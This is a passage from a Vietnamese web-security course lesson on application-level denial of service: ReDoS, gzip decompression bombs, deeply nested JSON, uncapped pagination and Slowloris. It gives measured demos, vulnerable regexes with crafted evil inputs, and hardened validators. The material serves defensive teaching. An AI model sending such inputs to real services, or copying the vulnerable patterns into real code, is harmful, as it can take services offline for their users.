      <td><code>?limit=999999</code>, mảng lớn, gửi header nhỏ giọt</td>
      <td>Cạn RAM/DB, treo CPU, hết sạch khe kết nối TCP</td>
      <td><code>CWE-770</code> · <code>A06:2025</code> / <code>API4:2023</code></td>
      <td>Ép trần <code>limit</code> &amp; mảng, dùng <code>Set</code>/<code>Map</code>, cấu hình timeout HTTP</td>
    </tr>
  </tbody>
</table>

<h3>2. ReDoS (Regular Expression Denial of Service) — mê cung quay lui đóng băng Event Loop</h3>
<p>Để hiểu <strong>ReDoS (Tấn công từ chối dịch vụ qua biểu thức chính quy — CWE-1333)</strong> từ số 0, bạn cần biết regex thực sự chạy thế nào bên trong JavaScript (V8), Java (<code>java.util.regex</code>), Python (<code>re</code>) và PHP (PCRE). Cả bốn đều dùng bộ máy <strong>NFA quay lui (Backtracking Non-deterministic Finite Automaton)</strong>. Nói dễ hiểu, <em>NFA quay lui</em> nghĩa là: khi có nhiều cách khớp cùng một đoạn chữ, bộ máy chọn thử từng nhánh một; nếu đi vào ngõ cụt, nó <strong>lùi lại để thử nhánh kế tiếp</strong>. Không phải mọi bộ máy regex đều chạy kiểu này: các <strong>bộ máy tuyến tính (linear-time engine)</strong> như <code>regexp</code> của Go, <code>regex</code> của Rust và <strong>RE2</strong> của Google theo dõi đồng thời mọi trạng thái hợp lệ chỉ trong một lượt duyệt <code>O(n)</code>, nên hoàn toàn không bị quay lui bùng nổ.</p>
<p>Hãy hình dung bộ máy quay lui giống một người cầm phấn đi tìm lối ra trong mê cung. Hễ một mẫu regex có <em>nhiều hơn một cách</em> để chia hoặc khớp cùng một đoạn ký tự, bộ máy sẽ đoán thử nhánh đầu tiên và đi tới. Nếu chuỗi hợp lệ khớp trơn tru tới cuối, người đi mê cung ra cửa ngay lập tức — đó là lý do <strong>unit test với dữ liệu hợp lệ KHÔNG BAO GIỜ phát hiện ra ReDoS!</strong></p>
<p>Thảm hoạ xảy ra khi chuỗi <strong>sai ở đúng ký tự cuối cùng</strong> (ví dụ 26 chữ <code>a</code> rồi kết thúc bằng dấu <code>!</code>). Thay vì bỏ cuộc ngay, người đi mê cung lùi lại ngã rẽ gần nhất và thử <em>mọi cách chia nhóm có thể</em> trên 26 chữ <code>a</code> đó trước khi chịu thừa nhận là không khớp.</p>

<p>Nhìn kỹ mẫu trông rất vô hại <code>/^([a-zA-Z0-9]+)+$/</code>:</p>
<ul>
  <li>Chú ý phần <strong>lượng từ lồng nhau (nested quantifiers)</strong>: bên trong có dấu <code>+</code> ("một hoặc nhiều chữ/số"), bên ngoài lại bọc thêm dấu <code>+</code> ("lặp nhóm đó một hoặc nhiều lần").</li>
  <li>Với chuỗi dài <code>n</code> chữ <code>'a'</code> cộng dấu <code>'!'</code> ở cuối, có bao nhiêu cách cắt <code>n</code> chữ giống nhau thành các đoạn không rỗng? Ở mỗi khe giữa hai chữ kề nhau, bộ máy có 2 lựa chọn: "gộp chung một đoạn" hoặc "tách sang đoạn mới". Có <code>n - 1</code> khe nên tổng số nhánh phải thử là <strong>2^(n - 1)</strong>!</li>
  <li>Mỗi khi kẻ tấn công thêm đúng <strong>+1 ký tự</strong>, lượng việc phải làm <strong>tăng GẤP ĐÔI</strong>. Thêm <strong>+2 ký tự</strong>, thời gian chạy <strong>tăng GẤP 4 LẦN</strong>!</li>
</ul>

<p>Thử vẽ từng nhánh mà <code>/^([a-zA-Z0-9]+)+$/</code> phải đi qua chỉ với <strong>3 chữ cái</strong> (<code>"aaa!"</code>, tức <code>n = 3</code> → <code>2^(3-1) = 4</code> cách tách):</p>
<table>
  <thead>
    <tr>
      <th>Lần thử</th>
      <th>Cách NFA tách <code>"aaa"</code></th>
      <th>Đụng dấu <code>!</code> trước <code>$</code></th>
      <th>Bước kế tiếp</th>
    </tr>
  </thead>
  <tbody>
    <tr><td>1</td><td><code>("aaa")</code> — 1 nhóm 3 chữ</td><td>Sai ở <code>!</code></td><td>Quay lui để tách <code>"aaa"</code> kiểu khác</td></tr>
    <tr><td>2</td><td><code>("aa")("a")</code> — nhóm 2 + 1</td><td>Sai ở <code>!</code></td><td>Quay lui thử tiếp</td></tr>
    <tr><td>3</td><td><code>("a")("aa")</code> — nhóm 1 + 2</td><td>Sai ở <code>!</code></td><td>Quay lui thử tiếp</td></tr>
    <tr><td>4</td><td><code>("a")("a")("a")</code> — ba nhóm 1 chữ</td><td>Sai ở <code>!</code></td><td>Hết nhánh → trả về <code>false</code></td></tr>
  </tbody>
</table>
<p>Mới <code>n = 3</code> đã thử <code>2^2 = 4</code> nhánh; tới <code>n = 26</code> (<code>"aaaa...a!"</code>), bộ máy phải thử đủ <strong><code>2^25 = 33.554.432</code></strong> nhánh trước khi chịu trả về <code>false</code>!</p>

<p>Hai dạng khuôn mẫu điển hình tạo ra <strong>Evil Regex (Regex độc hại)</strong>:</p>
<ol>
  <li><strong>Lượng từ lồng nhau (độ phức tạp hàm mũ <code>O(2^n)</code>):</strong> <code>(a+)+$</code>, <code>([a-zA-Z0-9]+)+$</code>, <code>(&#92;w+&#92;s?)+$</code>, <code>(a*)*$</code>. Chỉ 30–35 ký tự đã đủ treo cứng một nhân CPU hàng phút.</li>
  <li><strong>Nhánh chọn trùng lặp hoặc ký tự đại diện mơ hồ đứng kề nhau (hàm mũ <code>O(2^n)</code> hoặc bậc hai <code>O(n^2)</code>):</strong> <code>(a|aa)+$</code>, <code>(a|a?)+$</code>, hoặc <code>^.*.*=$</code> (hai cụm <code>.*</code> tham lam tranh nhau cùng một chuỗi — đúng họ lỗi gây ra sự cố Cloudflare WAF toàn cầu năm 2019!).</li>
</ol>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Chuỗi độc nhỏ xíu đi vào</span><span class="lz-d">Kẻ tấn công gửi tên đăng nhập dài 27 ký tự <code>"aaaaaaaaaaaaaaaaaaaaaaaaaa!"</code> trong một request JSON đăng nhập/đăng ký bình thường.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">NFA đụng ngõ cụt ở dấu "!"</span><span class="lz-d">Regex <code>/^([a-zA-Z0-9]+)+$/</code> nuốt trọn 26 chữ <code>a</code> rồi thất bại khi chạm dấu <code>!</code> ngay trước mốc kết thúc <code>$</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Quay lui theo cấp số nhân</span><span class="lz-d">V8 lùi đi lùi lại thử hàng triệu cách tách nhóm khác nhau của 26 chữ cái đó, đốt 100% một nhân CPU theo kiểu đồng bộ.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Event Loop đóng băng</span><span class="lz-d">Vì JavaScript chạy đơn luồng, toàn bộ HTTP request, WebSocket và timer của mọi người dùng khác bị treo cứng cho tới khi regex chạy xong.</span></div>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-4-redos-a1.webp" alt="So sánh ReDoS quay lui bùng nổ làm đóng băng Event Loop đơn luồng với kiểm tra tuyến tính an toàn: bên trái, một gói tin độc nhỏ xíu nhốt nhân viên xử lý duy nhất vào mê cung rẽ nhánh theo cấp số nhân khiến toàn bộ hàng chờ người dùng phía sau bị đóng băng; bên phải, giới hạn độ dài và mẫu tuyến tính từ chối chuỗi độc ngay lập tức để dòng người dùng hợp lệ tiếp tục lưu thông."></p>
<p><em>Hình trên:</em> vì sao ReDoS đặc biệt chí mạng trên Node.js (xem thêm khoá <a href="/courses/nodejs">Node.js</a>). Vì mọi người dùng đi chung một luồng Event Loop, một regex quay lui dài 30 byte khoá cứng cửa đối với cả hàng dài khách vô tội đứng phía sau.</p>

<p><strong>Tận mắt xem V8 đóng băng Event Loop của máy bạn.</strong> Trước khi chạy Demo 1, nhớ nhanh 2 hàm JS nhỏ dùng trong script:</p>
<ul>
  <li><code>performance.now()</code> (từ <code>node:perf_hooks</code>): trả về mốc thời gian đơn điệu tính bằng mili-giây với độ chính xác rất cao (đo chuẩn từng phần nghìn giây hơn <code>Date.now()</code>).</li>
  <li><strong>Đo Event Loop Lag (Độ trễ vòng lặp sự kiện):</strong> nếu ta hẹn <code>setTimeout(cb, 10)</code> ngay trước khi gọi một hàm đồng bộ, một Event Loop khoẻ mạnh sẽ gọi <code>cb</code> sau khoảng 10 ms (độ trễ lag ≈ 0–2 ms). Nếu tác vụ CPU đồng bộ chặn cứng Event Loop suốt 250 ms, <code>cb</code> chỉ được chạy sau 250 ms — vậy con số <code>lag ≈ 240 ms</code> chính là khoảng thời gian mọi người dùng khác bị đóng băng!</li>
</ul>

<pre><code class="language-javascript"><span class="tok-comment">// Chạy cục bộ: node chay/sec-6-4-redos/01-redos-dong-bang-event-loop.mjs</span>
<span class="tok-comment">// [LỖI 1] Lượng từ lồng nhau: quay lui hàm mũ O(2^n)</span>
export const VULN_USERNAME_RE = /^([a-zA-Z0-9]+)+$/;

<span class="tok-comment">// [LỖI 2] Hai .* tham lam kề nhau: quay lui bậc hai O(n^2)</span>
export const VULN_ASSIGN_RE = /^.*.*=$/;

<span class="tok-comment">// [AN TOÀN] Regex tuyến tính + kiểm độ dài cứng TRƯỚC khi chạy regex</span>
export const MAX_USERNAME_LEN = 64;
export const SAFE_USERNAME_RE = /^[a-zA-Z0-9]{3,64}$/;

export function validateUsernameSafe(input) {
  if (typeof input !== 'string') {
    return { ok: false, reason: 'ERR_TYPE: username must be a string' };
  }
  if (input.length &gt; MAX_USERNAME_LEN) {
    return { ok: false, reason: &#96;ERR_TOO_LONG: length &#36;{input.length} exceeds max &#36;{MAX_USERNAME_LEN}&#96; };
  }
  if (!SAFE_USERNAME_RE.test(input)) {
    return { ok: false, reason: 'ERR_FORMAT: only 3-64 ASCII letters/digits allowed' };
  }
  return { ok: true, value: input };
}</code></pre>

<div class="out">=== PHASE A: VULNERABLE REGEX (EXPONENTIAL BACKTRACKING O(2^n)) ===
Pattern: /^([a-zA-Z0-9]+)+$/  |  Evil input: "a".repeat(n) + "!"

  n=16 (17 chars) -&gt; match=false | time=0.47 ms
  n=18 (19 chars) -&gt; match=false | time=1.71 ms
  n=20 (21 chars) -&gt; match=false | time=6.92 ms
  n=22 (23 chars) -&gt; match=false | time=27.64 ms
  n=24 (25 chars) -&gt; match=false | time=115.59 ms
  n=26 (27 chars) -&gt; match=false | time=453.84 ms

=== PHASE B: EVENT LOOP FREEZE PROOF (10ms timer during 1 evil request) ===
  [UNSAFE] 1 evil input (n=25, 26 chars): regex=251.01 ms | 10ms timer delayed by lag=241.34 ms
  [SAFE]   same input   (n=25, 26 chars): regex=0.06 ms | 10ms timer delayed by lag=2.18 ms

=== PHASE C: POLYNOMIAL ReDoS O(n^2) (Pattern: /^.*.*=$/) ===
  n=2000 -&gt; match=false | time=6.37 ms
  n=4000 -&gt; match=false | time=25.40 ms
  n=8000 -&gt; match=false | time=104.43 ms

=== PHASE D: HARDENED VALIDATOR (LENGTH CAP + LINEAR REGEX) ===
  [normal_user] ok=true | time=0.056 ms | value=cuong2026
  [evil_26    ] ok=false | time=0.003 ms | ERR_FORMAT: only 3-64 ASCII letters/digits allowed
  [evil_50000 ] ok=false | time=0.002 ms | ERR_TOO_LONG: length 50001 exceeds max 64</div>

<p>Hãy dừng lại đọc kỹ từng con số thật vừa chạy ra:</p>
<ul>
  <li><strong>Phase A (Hàm mũ <code>O(2^n)</code>):</strong> mỗi lần thêm đúng <strong>+2 ký tự</strong>, thời gian chạy vọt lên khoảng <strong>4 lần</strong>: <code>0.47 ms -&gt; 1.71 ms -&gt; 6.92 ms -&gt; 27.64 ms -&gt; 115.59 ms -&gt; 453.84 ms</code>! Thử tính tiếp: chỉ tới <code>n=34</code> (username dài vẻn vẹn 35 ký tự!), <code>453 ms * 4^4</code> đã xấp xỉ <strong>gần 2 phút đóng băng hoàn toàn</strong> từ một request duy nhất.</li>
  <li><strong>Phase B (Chứng minh Event Loop đóng băng):</strong> một <code>setTimeout</code> 10 ms vô tội hẹn chạy ngay cạnh chuỗi độc 26 ký tự đã bị trì hoãn tới <strong>241.34 ms</strong> — mọi API khác của hàng trăm người dùng trên tiến trình Node.js đó đều đứng im trong suốt khoảng thời gian này. Khi thay bằng bộ kiểm an toàn, cũng chuỗi 26 ký tự ấy chỉ tốn <code>0.06 ms</code> và timer chạy bình thường.</li>
  <li><strong>Phase C (ReDoS bậc hai <code>O(n^2)</code>):</strong> tăng gấp đôi độ dài <code>2000 -&gt; 4000 -&gt; 8000</code> làm thời gian tăng gấp 4 (<code>6.37 ms -&gt; 25.40 ms -&gt; 104.43 ms</code>). Nếu kẻ xấu gửi bình luận 100.000 ký tự mà bạn không chặn độ dài, riêng một regex bậc hai này đã đốt hơn <strong>15 giây</strong> CPU!</li>
  <li><strong>Phase D (Bản vá):</strong> kiểm <code>input.length &gt; 64</code> <em>trước</em> khi gọi regex đã loại bỏ chuỗi 50.001 ký tự trong đúng <strong>0.002 ms</strong>, còn việc làm phẳng <code>([a-zA-Z0-9]+)+</code> thành <code>^[a-zA-Z0-9]{3,64}$</code> triệt tiêu hoàn toàn hiện tượng quay lui (<code>0.003 ms</code>).</li>
</ul>

<p><strong>Cách viết lại một regex xấu (Trước → Sau):</strong> nguyên tắc cốt lõi là bỏ sạch sự mơ hồ để mỗi ký tự chỉ thuộc về <em>duy nhất một</em> cụm — làm phẳng lượng từ lồng nhau, bắt buộc có ký tự ngăn cách giữa các từ lặp lại, và thay các ký tự đại diện tranh chấp bằng lớp phủ định:</p>
<table>
  <thead>
    <tr>
      <th>Mẫu xấu (Trước)</th>
      <th>Vì sao quay lui</th>
      <th>Cách viết lại tuyến tính (Sau)</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>^([a-zA-Z0-9]+)+$</code></td>
      <td>Lượng từ <code>+</code> lồng trong <code>+</code> sinh ra <code>2^(n-1)</code> cách chia chữ</td>
      <td><code>^[a-zA-Z0-9]{3,64}$</code> (hoặc <code>^[a-zA-Z0-9]+$</code>) — một lượng từ phẳng duy nhất</td>
    </tr>
    <tr>
      <td><code>^(&#92;w+&#92;s?)+$</code></td>
      <td>Khoảng trắng tuỳ chọn <code>&#92;s?</code> khiến các cụm <code>&#92;w+</code> liền nhau gộp/tách theo cấp số nhân</td>
      <td><code>^&#92;w+(?:&#92;s&#92;w+)*$</code> — bắt buộc có khoảng trắng ngăn rõ từng từ</td>
    </tr>
    <tr>
      <td><code>^.*.*=$</code></td>
      <td>Hai cụm <code>.*</code> tham lam tranh nhau cùng phần đầu với độ phức tạp <code>O(n^2)</code></td>
      <td><code>^[^=]*=$</code> (nếu không có dấu <code>=</code> trước đó) hoặc <code>^.*=$</code> (chỉ một <code>.*</code>)</td>
    </tr>
  </tbody>
</table>
<p><strong>Lưu ý riêng cho JavaScript &amp; cách dùng RE2 trong Node.js:</strong> Khác với Java hay PCRE, <code>RegExp</code> gốc của JavaScript <strong>không</strong> hỗ trợ possessive quantifier (<code>++</code> — lượng từ chiếm giữ) hay atomic group (<code>(?&gt;...)</code> — nhóm nguyên tử); JS chỉ có mẹo mô phỏng nâng cao bằng lookahead kết hợp tham chiếu ngược <code>(?=(...))&#92;1</code> (khó đọc, nên vẫn ưu tiên viết lại regex tuyến tính rõ ràng). Khi cần đảm bảo tuyệt đối thời gian chạy tuyến tính <code>O(n)</code> trong Node.js, hãy cài gói npm <strong><code>re2</code></strong> (binding C++ native của Google RE2 cho V8: <code>new RE2('^[a-zA-Z0-9]{3,64}$').test(input)</code>) — lưu ý đánh đổi là RE2 cố tình <strong>không hỗ trợ backreference (<code>&#92;1</code> — tham chiếu ngược) và lookaround (<code>(?=...)</code>, <code>(?&lt;!...)</code> — nhìn trước/sau)</strong> để giữ cam kết tuyến tính. Nếu bắt buộc chạy regex tự do do người dùng nhập với đủ cú pháp JS, hãy chạy nó trong một <code>node:worker_threads</code> Worker riêng kèm timeout gọi <code>worker.terminate()</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Tôi bọc regex trong <code>Promise.race</code> kèm <code>setTimeout</code> 100 ms để regex nào chạy lâu thì tự huỷ!"</strong> Đây là một trong những hiểu nhầm nguy hiểm nhất khi làm Node.js! Vì <code>RegExp.prototype.test()</code> chạy <strong>đồng bộ (synchronous)</strong> trên chính luồng Event Loop duy nhất, JavaScript <strong>KHÔNG THỂ chạy callback của <code>setTimeout</code> khi regex đang kẹt quay lui</strong>. Bộ hẹn giờ của bạn sẽ nằm chờ suốt 60 giây trong hàng đợi rồi mới nổ <em>sau khi</em> server đã treo cứng đủ 60 giây! Muốn chặn ReDoS thật sự: (1) luôn giới hạn độ dài chuỗi trước, (2) viết lại regex tuyến tính (không lượng từ lồng nhau hay nhánh trùng lặp) hoặc dùng engine tuyến tính <strong>RE2</strong> (gói <code>re2</code> cho Node.js, <code>com.google.re2j</code> cho Java), và (3) nếu bắt buộc phải chạy regex do người dùng tự nhập (vd công cụ tìm kiếm nâng cao), hãy chạy nó trong một <code>worker_threads</code> Worker riêng để luồng chính có thể cắt ngang bằng <code>worker.terminate()</code>.</p></div>

<h3>3. Payload khổng lồ, JSON lồng sâu và Bom giải nén (Decompression Bomb)</h3>
<p>CPU mới là một nửa câu chuyện. Nửa còn lại của việc tự gây DoS là <strong>làm cạn RAM và tràn ngăn xếp lời gọi (Call Stack)</strong> — nối tiếp trực tiếp phần giới hạn kích thước tệp ở <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a> và XML Bomb (Billion Laughs) ta đã gặp ở <a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Bài 6.3</a>.</p>

<p>Dưới đây là ba kiểu tấn công bằng payload liên tục đánh sập các API Node.js và Java thật:</p>
<ol>
  <li><strong>Thân HTTP thô quá cỡ (CWE-400 / CWE-770):</strong> hàm <code>express.json()</code> mặc định của Express đặt mức an toàn là <code>100kb</code> — nhưng nhiều lập trình viên lại nâng toàn cục lên <code>50mb</code> chỉ để một route nhận ảnh Base64. Hãy nhớ: một chuỗi JSON 50 MB <em>không</em> chỉ tốn 50 MB RAM! Node phải giữ các Buffer thô, chuyển sang chuỗi UTF-16 trong JavaScript (tốn gấp đôi với chữ ASCII), rồi <code>JSON.parse()</code> cấp phát hàng loạt đối tượng V8 chiếm gấp nhiều lần kích thước đầu vào. Chỉ cần <strong>vài request 50 MB gửi cùng lúc</strong> là container Node.js vượt trần heap và chết ngay với <code>FATAL ERROR: Reached heap limit Allocation failed - JavaScript heap out of memory</code>!</li>
  <li><strong>Bom giải nén Gzip (Gzip Decompression Bomb — CWE-409):</strong> giao thức HTTP cho phép client nén thân request bằng header <code>Content-Encoding: gzip</code> (và middleware như <code>body-parser</code> của Express mặc định tự giải nén gói gzip nếu bạn không tắt!). Vì 5 MB chữ <code>'A'</code> lặp lại nén gọn xuống chỉ còn khoảng <strong>5 KB</strong> (tỷ lệ khuếch đại hơn <strong>1.000 lần</strong>), kẻ xấu có thể gửi một request 5 KB lọt êm qua cổng chặn 100 KB ở proxy — rồi bung thành 5 MB (hoặc 500 MB từ gói 500 KB!) ngay trong RAM server khi bạn giải nén! (Ở luồng tải tệp lên, chiêu tương tự gọi là <strong>Zip Bomb</strong> — tiêu biểu là <code>42.zip</code> cổ điển và <code>zbsm.zip</code> không đệ quy năm 2019 của David Fifield: ~42 KB bung ra ~5,5 GB.)</li>
  <li><strong>JSON lồng nhau quá sâu (Deeply Nested JSON — CWE-400):</strong> một chuỗi JSON dạng <code>{"a":{"a":{"a":...}}}</code> lồng 12.000 tầng chỉ nặng khoảng <strong>~72 KB</strong> — lọt gọn qua giới hạn body <code>100kb</code>! Thế nhưng hễ bất kỳ middleware, hàm map dữ liệu hay hàm làm sạch nào của bạn duyệt qua object đó bằng đệ quy ngây thơ, JavaScript lập tức nổ ngăn xếp với <code>RangeError: Maximum call stack size exceeded</code>.</li>
</ol>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-4-redos-a2.webp" alt="Bom giải nén và payload khổng lồ làm nổ bộ nhớ so với phòng thủ giới hạn kích thước đa tầng: bên trái, một gói nén nhỏ xíu đi qua cửa không chốt chặn rồi bung phồng khổng lồ làm vỡ thanh RAM máy chủ; bên phải, bốn chốt kiểm liên tiếp (cổng proxy, bộ đếm byte luồng, van chặn giải nén và thước đo độ sâu) ngắt kết nối sớm để RAM máy chủ luôn xanh ổn định."></p>
<p><em>Hình trên:</em> vì sao phải giới hạn kích thước ở <strong>mọi</strong> công đoạn biến đổi dữ liệu. Một viên nén 5 KB trông vô hại ở cửa trước cho tới khi bạn để nó bung tự do trong bộ nhớ.</p>

<p><strong>Tận mắt xem cả ba kiểu tấn công payload — và cách đếm byte trên luồng (stream) cắt sớm dứt điểm chúng — trong Demo 2</strong> (dùng sẵn <code>node:zlib</code> và <code>node:stream</code> của Node.js, không cài gói ngoài):</p>

<pre><code class="language-javascript"><span class="tok-comment">// Chạy cục bộ: node chay/sec-6-4-redos/02-payload-va-bom-giai-nen.mjs</span>
<span class="tok-comment">// Giải nén gzip theo luồng, giới hạn đồng thời CẢ byte nén lẫn byte sau giải nén</span>
export function gunzipBounded(
  compressedStream,
  {
    maxCompressedBytes = MAX_RAW_BYTES,
    maxDecompressedBytes = MAX_DECOMPRESSED_BYTES,
    destroyInputOnError = true,
  } = {},
) {
  return new Promise((resolve, reject) =&gt; {
    const gunzip = zlib.createGunzip();
    const outChunks = [];
    let compressedBytes = 0;
    let decompressedBytes = 0;
    let settled = false;

    const fail = (code, statusCode, message) =&gt; {
      if (settled) return;
      settled = true;
      compressedStream.unpipe(gunzip);
      gunzip.destroy();
      if (destroyInputOnError) compressedStream.destroy(); else compressedStream.pause();
      const err = new Error(message);
      err.code = code;
      err.statusCode = statusCode;
      reject(err);
    };

    compressedStream.on('data', (chunk) =&gt; {
      compressedBytes += chunk.length;
      if (compressedBytes &gt; maxCompressedBytes) {
        fail('ERR_COMPRESSED_TOO_LARGE', 413, &#96;ERR_COMPRESSED_TOO_LARGE: compressed body exceeded &#36;{maxCompressedBytes} bytes&#96;);
      }
    });

    gunzip.on('data', (chunk) =&gt; {
      decompressedBytes += chunk.length;
      if (decompressedBytes &gt; maxDecompressedBytes) {
        fail('ERR_DECOMPRESSED_TOO_LARGE', 413, &#96;ERR_DECOMPRESSED_TOO_LARGE: decompressed output exceeded &#36;{maxDecompressedBytes} bytes (stopped at &#36;{decompressedBytes} bytes)&#96;);
        return;
      }
      outChunks.push(chunk);
    });

    gunzip.on('end', () =&gt; {
      if (!settled) { settled = true; resolve(Buffer.concat(outChunks, decompressedBytes)); }
    });
    compressedStream.on('error', (e) =&gt; fail('ERR_STREAM', 400, e.message));
    gunzip.on('error', (e) =&gt; fail('ERR_INVALID_GZIP', 400, &#96;ERR_INVALID_GZIP: &#36;{e.message}&#96;));
    compressedStream.pipe(gunzip);
  });
}</code></pre>

<div class="out">=== PART 1: GZIP DECOMPRESSION BOMB (CWE-409) ===
  Original: 5242880 bytes (5 MB) -&gt; Gzipped: 5129 bytes (~1022x expansion!)
  [UNSAFE] gunzipSync accepted 5129 B and allocated 5242880 bytes in RAM!
  [SAFE]   BLOCKED (HTTP 413) -&gt; ERR_DECOMPRESSED_TOO_LARGE: decompressed output exceeded 262144 bytes (stopped at 278528 bytes)
  [SAFE]   Normal gzip (45 B -&gt; 25 B) PASS -&gt; {"room":"B301","seats":4}

=== PART 2: CHUNKED STREAM WITHOUT Content-Length (EARLY 413 ABORT) ===
  [SAFE]   200 KB chunked body -&gt; BLOCKED (HTTP 413) -&gt; ERR_PAYLOAD_TOO_LARGE: stream exceeded 65536 bytes (stopped at 81920 bytes)

=== PART 3: DEEPLY NESTED JSON (12,000 LEVELS, ONLY ~72 KB) ===
  Payload size: 72001 bytes (fits inside a 100 KB body limit!)
  [UNSAFE] Recursive walker crashed -&gt; RangeError: Maximum call stack size exceeded
  [SAFE]   Iterative depth guard -&gt; BLOCKED (HTTP 400) -&gt; ERR_JSON_TOO_DEEP: nesting depth exceeded max 20</div>

<p>Nhìn kỹ ba kết quả thực chứng vừa in ra:</p>
<ul>
  <li><strong>Phần 1 (Khuếch đại 1.022 lần):</strong> chỉ <code>5.129</code> byte gzip đã bung thành <code>5.242.880</code> byte (5 MB) trong RAM khi dùng <code>gunzipSync</code>. Với <code>gunzipBounded</code>, luồng bị ngắt ngay tại mốc <code>278.528</code> byte (mảnh đầu tiên vượt trần 256 KB), trả HTTP <code>413</code> và tránh cấp phát hơn 94% lượng RAM vô ích — trong khi JSON nén hợp lệ vẫn đi qua êm ru!</li>
  <li><strong>Phần 2 (Cắt sớm không cần <code>Content-Length</code>):</strong> ngay cả khi client gửi theo kiểu <code>Transfer-Encoding: chunked</code> (truyền từng mảnh, không hề khai kích thước trước), <code>readStreamBounded</code> vẫn cắt luồng ngay ở <code>81.920</code> byte (5 mảnh × 16 KB) chứ không đọc hết 200 KB.</li>
  <li><strong>Phần 3 (Kiểm độ sâu không đệ quy):</strong> để ý rằng <code>assertMaxJsonDepth</code> dùng vòng lặp với mảng ngăn xếp tự quản lý <code>const stack = [{ node: root, depth: 0 }]</code> thay vì gọi đệ quy chính nó — nhờ vậy nó kiểm được cây JSON 12.000 tầng rồi ném lỗi <code>400 ERR_JSON_TOO_DEEP</code> an toàn mà không bao giờ làm tràn Call Stack của JavaScript!</li>
</ul>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Tôi đã kiểm tra <code>Number(req.headers['content-length']) &gt; 65536</code> ở middleware rồi nên payload khổng lồ không lọt được."</strong> Đừng bao giờ chỉ tin header <code>Content-Length</code>! Thứ nhất, kẻ tấn công có thể bỏ hẳn header này bằng cách gửi <code>Transfer-Encoding: chunked</code> — lúc đó <code>req.headers['content-length']</code> là <code>undefined</code> và phép so sánh <code>&gt; 65536</code> trả về <code>false</code>! Thứ hai, kẻ xấu có thể gửi gói <code>Content-Encoding: gzip</code> có <code>Content-Length</code> chỉ <code>5.129</code> byte nhưng bung thành 5 MB+ trong RAM. Chỉ dùng <code>Content-Length</code> như bước <em>từ chối sớm phụ trợ</em>, còn chốt chặn thật sự BẮT BUỘC phải <strong>đếm số byte thực tế chảy trên luồng VÀ byte sau giải nén</strong> (hoặc tắt luôn giải nén request body bằng <code>express.json({ inflate: false, limit: '64kb' })</code> nếu client không cần gửi body nén).</p></div>

<h3>4. Những cái bẫy DoS "vô hình" khác trong code: phân trang không trần, vòng lặp O(n^2) và Slowloris</h3>
<p>Ngay cả khi regex đã tuyến tính và thân request bị khoá ở 64 KB, ba lỗi cực kỳ phổ biến khác trong code backend vẫn đủ sức hạ gục máy chủ của bạn:</p>
<ol>
  <li><strong>Phân trang và xử lý hàng loạt không đặt trần (OWASP <code>API4:2023 Unrestricted Resource Consumption — Tiêu thụ tài nguyên không giới hạn</code>):</strong> xét tuyến <code>GET /api/bookings?page=1&amp;limit=20</code> nơi lập trình viên viết <code>take: Number(req.query.limit) || 20</code>. Kẻ xấu đổi URL thành <code>?limit=999999</code>. PostgreSQL kéo hàng trăm nghìn dòng lên, Prisma tạo hàng trăm nghìn object JS trong RAM, rồi <code>JSON.stringify()</code> đóng băng Event Loop khi xuất phản hồi nặng hàng trăm MB! Lỗi tương tự xảy ra ở tuyến thao tác hàng loạt như <code>POST /api/bookings/bulk-delete</code> nhận mảng <code>{ "ids": [ ... 50.000 phần tử ... ] }</code> không kiểm độ dài. Cách vá: <strong>luôn ép trần <code>limit</code> ở server</strong> (vd <code>1..100</code>, mặc định <code>20</code>) và giới hạn độ dài mọi mảng đầu vào (vd tối đa <code>50</code> phần tử).</li>
  <li><strong>DoS độ phức tạp thuật toán (<code>O(n^2)</code> trong logic nghiệp vụ):</strong> kiểm tra từng ID người dùng gửi lên có nằm trong danh sách chặn hay không bằng <code>blockedIds.includes(id)</code> bên trong vòng lặp tốn tới <code>O(n * m)</code> phép so sánh. Đổi danh sách chặn sang <code>Set</code> (tra cứu trung bình <code>O(1)</code>), cả thao tác tụt thẳng xuống <code>O(n + m)</code>!</li>
  <li><strong>Thiếu timeout HTTP &amp; Slowloris (Tấn công nhỏ giọt):</strong> điều gì xảy ra nếu kẻ xấu mở 500 kết nối TCP tới server rồi cứ <strong>10 giây gửi đúng 1 byte header</strong> mà không bao giờ gửi xong request? Nếu thiếu timeout chặt, cả 500 socket cứ nằm giữ chỗ mãi cho tới khi server hết khe kết nối và từ chối người dùng thật. Luôn cấu hình timeout ở <strong>cả hai lớp</strong>: Nginx (<code>client_header_timeout</code>, <code>client_body_timeout</code>) và Node.js <code>http.Server</code> (<code>headersTimeout</code>, <code>requestTimeout</code>, <code>keepAliveTimeout</code>, <code>maxHeadersCount</code> — lưu ý Node.js đời mới có giá trị mặc định an toàn hơn như <code>headersTimeout = 60s</code> và <code>requestTimeout = 300s</code>, nhưng vẫn quá rộng rãi cho REST API công khai và nên siết xuống 10–30 giây!).</li>
</ol>

<p><strong>Chạy Demo 3</strong> để thấy tận mắt chênh lệch byte và mili-giây giữa phân trang thả lỏng vs. ép trần, và giữa <code>Array.includes</code> (<code>O(n*m)</code>) vs. <code>Set.has</code> (<code>O(n+m)</code>):</p>

<pre><code class="language-javascript"><span class="tok-comment">// Chạy cục bộ: node chay/sec-6-4-redos/03-gioi-han-phan-trang-va-o-n2.mjs</span>
export const DEFAULT_PAGE_LIMIT = 20;
export const MAX_PAGE_LIMIT = 100;

export function normalizePagination(query = {}) {
  const rawPage = Number.parseInt(String(query.page ?? '1'), 10);
  const rawLimit = Number.parseInt(String(query.limit ?? DEFAULT_PAGE_LIMIT), 10);

  const page = Number.isFinite(rawPage) &amp;&amp; rawPage &gt;= 1 ? Math.min(rawPage, 1000) : 1;
  const limit = Number.isFinite(rawLimit) &amp;&amp; rawLimit &gt;= 1
